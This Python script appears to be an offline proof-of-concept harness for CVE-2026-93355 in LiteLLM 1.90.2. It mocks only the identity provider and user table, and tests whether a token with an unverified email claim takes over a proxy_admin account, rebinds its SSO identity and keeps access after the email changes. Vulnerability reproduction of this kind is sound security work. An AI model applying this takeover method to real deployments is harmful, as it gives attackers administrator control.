#!/usr/bin/env python3
"""Offline CVE-2026-93355 harness using LiteLLM's real 1.90.2 code.

Only the IdP and Prisma user table are mocked. Signature verification, claim
extraction, email fallback, and SSO rebind are LiteLLM implementations.
"""
import asyncio
from collections.abc import Mapping

from litellm.proxy._types import LiteLLM_JWTAuth
from litellm.caching.caching import DualCache
from litellm.proxy.auth.auth_checks import _get_fuzzy_user_object
from litellm.proxy.auth.handle_jwt import JWTHandler


class UserRow:
    def __init__(self, user_id, user_email, user_role, sso_user_id):
        self.user_id = user_id
        self.user_email = user_email
        self.user_role = user_role
        self.sso_user_id = sso_user_id
        self.organization_memberships = None


class UserTable:
    def __init__(self, row):
        self.row = row
        self.update_calls = []

    @staticmethod
    def matches(row, where):
        for field, condition in where.items():
            actual = getattr(row, field, None)
            if isinstance(condition, Mapping) and "equals" in condition:
                expected = condition["equals"]
                if condition.get("mode") == "insensitive":
                    if actual is None or str(actual).lower() != str(expected).lower():
                        return False
                elif actual != expected:
                    return False
            elif actual != condition:
                return False
        return True

    async def find_unique(self, *, where, include=None):
        return self.row if self.matches(self.row, where) else None

    async def find_first(self, *, where, include=None):
        return self.row if self.matches(self.row, where) else None

    async def update(self, *, where, data):
        self.update_calls.append({"where": dict(where), "data": dict(data)})
        if not self.matches(self.row, where):
            return None
        for key, value in data.items():
            setattr(self.row, key, value)
        return self.row


class FakePrisma:
    def __init__(self, row):
        self.db = type("Db", (), {})()
        self.db.litellm_usertable = UserTable(row)


async def drain_background_tasks():
    pending = [task for task in asyncio.all_tasks() if task is not asyncio.current_task()]
    if pending:
        await asyncio.gather(*pending, return_exceptions=True)


async def _run(token1, token2, subject, victim_email):
    handler = JWTHandler()
    handler.user_api_key_cache = DualCache()
    handler.litellm_jwtauth = LiteLLM_JWTAuth(
        user_id_jwt_field="sub", user_email_jwt_field="email", user_id_upsert=False
    )
    claims1 = await handler.auth_jwt(token1)
    claims2 = await handler.auth_jwt(token2)
    if claims1.get("email_verified") is not False:
        raise RuntimeError("JWT negative-claim fixture was not preserved")

    extracted_id = handler.get_user_id(token=claims1, default_value=None)
    extracted_email = handler.get_user_email(token=claims1, default_value=None)
    victim = UserRow("victim-admin-subject", victim_email, "proxy_admin", "victim-admin-subject")
    client = FakePrisma(victim)
    resolved1 = await _get_fuzzy_user_object(
        prisma_client=client, sso_user_id=extracted_id, user_email=extracted_email
    )
    await drain_background_tasks()
    takeover = resolved1 is victim and resolved1.user_role == "proxy_admin"
    rebound = victim.sso_user_id == subject

    victim.user_email = "rotated-admin@lab.invalid"
    extracted_id2 = handler.get_user_id(token=claims2, default_value=None)
    extracted_email2 = handler.get_user_email(token=claims2, default_value=None)
    resolved2 = await _get_fuzzy_user_object(
        prisma_client=client, sso_user_id=extracted_id2, user_email=extracted_email2
    )
    await drain_background_tasks()
    persistent = resolved2 is victim and resolved2.user_role == "proxy_admin"
    return {
        "jwt_signature_validation": "passed for both tokens using LiteLLM JWTHandler",
        "unverified_email_claim_preserved": True,
        "initial_takeover": takeover,
        "sso_rebind_write_observed": rebound,
        "persistent_takeover_after_email_rotation": persistent,
        "rebind_write_count": len(client.db.litellm_usertable.update_calls),
    }


def offline_jwt_takeover(token1, token2, subject, victim_email):
    return asyncio.run(_run(token1, token2, subject, victim_email))
